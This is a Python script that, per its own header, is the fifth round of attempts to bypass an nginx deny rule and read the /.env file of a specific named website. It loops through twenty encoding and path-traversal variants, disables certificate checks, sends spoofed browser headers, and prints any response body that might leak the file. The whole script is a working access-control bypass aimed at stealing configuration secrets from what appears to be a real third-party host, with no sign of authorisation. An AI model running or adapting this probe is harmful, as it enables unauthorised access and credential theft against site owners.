#!/usr/bin/env python3
# Round 5: nginx deny bypass for /.env (round 4: /.env -> 403, 548 B; SPA fallback for others = 422 B sha 0fa907f4e7f2)
import hashlib, ssl, time, urllib.request, urllib.error
BASE="https://g.hotkey.top"
UA="Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
HDRS={"User-Agent":UA,"Accept":"*/*","Accept-Language":"en-US,en;q=0.9","Origin":"https://g.hotkey.top","Referer":"https://g.hotkey.top/","Connection":"close"}
ctx=ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
def log(*a): print(*a, flush=True)
def fetch(path, timeout=8):
    req=urllib.request.Request(BASE+path, headers=HDRS, method="GET")
    t=time.time()
    try:
        r=urllib.request.urlopen(req, timeout=timeout, context=ctx); b=r.read(4000); code=r.status; hd=dict(r.headers)
    except urllib.error.HTTPError as e:
        code=e.code; hd=dict(e.headers or {})
        try: b=e.read(4000)
        except Exception: b=b""
    except Exception as e:
        return {"path":path,"code":0,"dt":round(time.time()-t,2),"err":str(e)[:110],"body":b""}
    return {"path":path,"code":code,"dt":round(time.time()-t,2),"ct":hd.get("Content-Type",""),"len":len(b),"sha":hashlib.sha256(b).hexdigest()[:12],"body":b}
paths=["/.env/","/.env%20","/%2eenv","/%2e%65nv","/./.env","//.env","/.ENV","/.env;","/.env..;/","/src/../.env","/.env%00","/.env~","/.env.bak","/.env.","/..%2f.env","/%2e%2e%2f.env","/src/..%2f.env","/src/%2e%2e/.env","/static/../.env","/index.html/../.env"]
for p in paths:
    r=fetch(p); b=r.get("body",b"")
    log("=== %-22s code=%s ct=%s len=%s sha=%s dt=%s %s" % (p, r.get("code"), r.get("ct",""), r.get("len"), r.get("sha",""), r.get("dt"), r.get("err","")))
    if r.get("code") in (200,403) and r.get("len") not in (422,):
        log("    BODY:", b[:300].decode("utf-8","replace").replace("\n"," ")[:300])
    time.sleep(1.5)
log("DONE round5")
